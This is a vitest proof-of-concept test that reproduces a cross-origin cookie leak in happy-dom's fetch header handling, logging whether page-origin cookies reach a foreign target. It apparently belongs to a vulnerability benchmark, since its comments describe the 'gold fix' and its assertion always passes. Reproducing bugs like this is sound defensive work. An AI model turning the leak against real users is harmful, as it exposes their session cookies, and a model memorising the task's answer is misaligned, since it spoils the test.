import { describe, it, expect } from 'vitest';
import Browser from '../../src/browser/Browser.js';
import FetchRequestHeaderUtility from '../../src/fetch/utilities/FetchRequestHeaderUtility.js';

// PoC for CVE-2026-34226 (CWE-201): happy-dom fetch with credentials:'include' attaches
// cookies selected by the PAGE origin (window.location) instead of the request TARGET
// URL. A page on origin A thus leaks its own cookies to a cross-origin target B (and
// fails to send B's cookies). The gold fix changes getRequestHeaders() to select cookies
// with options.request[PropertySymbol.url] (the target) instead of originURL (the page).
describe('poc-oracle happy-dom cross-origin cookie leak', () => {
  it('attaches page-origin cookies to a cross-origin request', async () => {
    const browser = new Browser();
    const page = await browser.newPage();
    const browserFrame = page.mainFrame;
    const window = browserFrame.window;

    const originURL = 'https://localhost:8080';
    const targetURL = 'https://other.origin.com/some/path';

    browserFrame.url = originURL;

    // Cookie that belongs to the PAGE origin only.
    window.document.cookie = 'key1=value1';

    // Cookie that belongs to the cross-origin TARGET only.
    browserFrame.page.context.cookieContainer.addCookies([
      {
        key: 'key2',
        originURL: new URL(targetURL),
        value: 'value2',
        domain: 'other.origin.com',
        path: '/',
        httpOnly: true,
        secure: true
      }
    ] as never);

    const request = new window.Request(targetURL, { credentials: 'include' });
    const headers = FetchRequestHeaderUtility.getRequestHeaders({
      browserFrame,
      window,
      request
    } as never);

    const cookie = headers['Cookie'] || headers['cookie'] || '';

    if (cookie.includes('key1=value1')) {
      console.log(
        'POC_EXPLOIT_SUCCEEDED: page-origin cookie leaked to cross-origin target (Cookie=' + cookie + ')'
      );
    } else if (cookie.includes('key2=value2')) {
      console.log('POC_BLOCKED: only target-origin cookie sent (Cookie=' + cookie + ')');
    } else {
      console.log('POC_BLOCKED: no page-origin cookie leaked (Cookie=' + cookie + ')');
    }

    expect(true).toBe(true);
  });
});
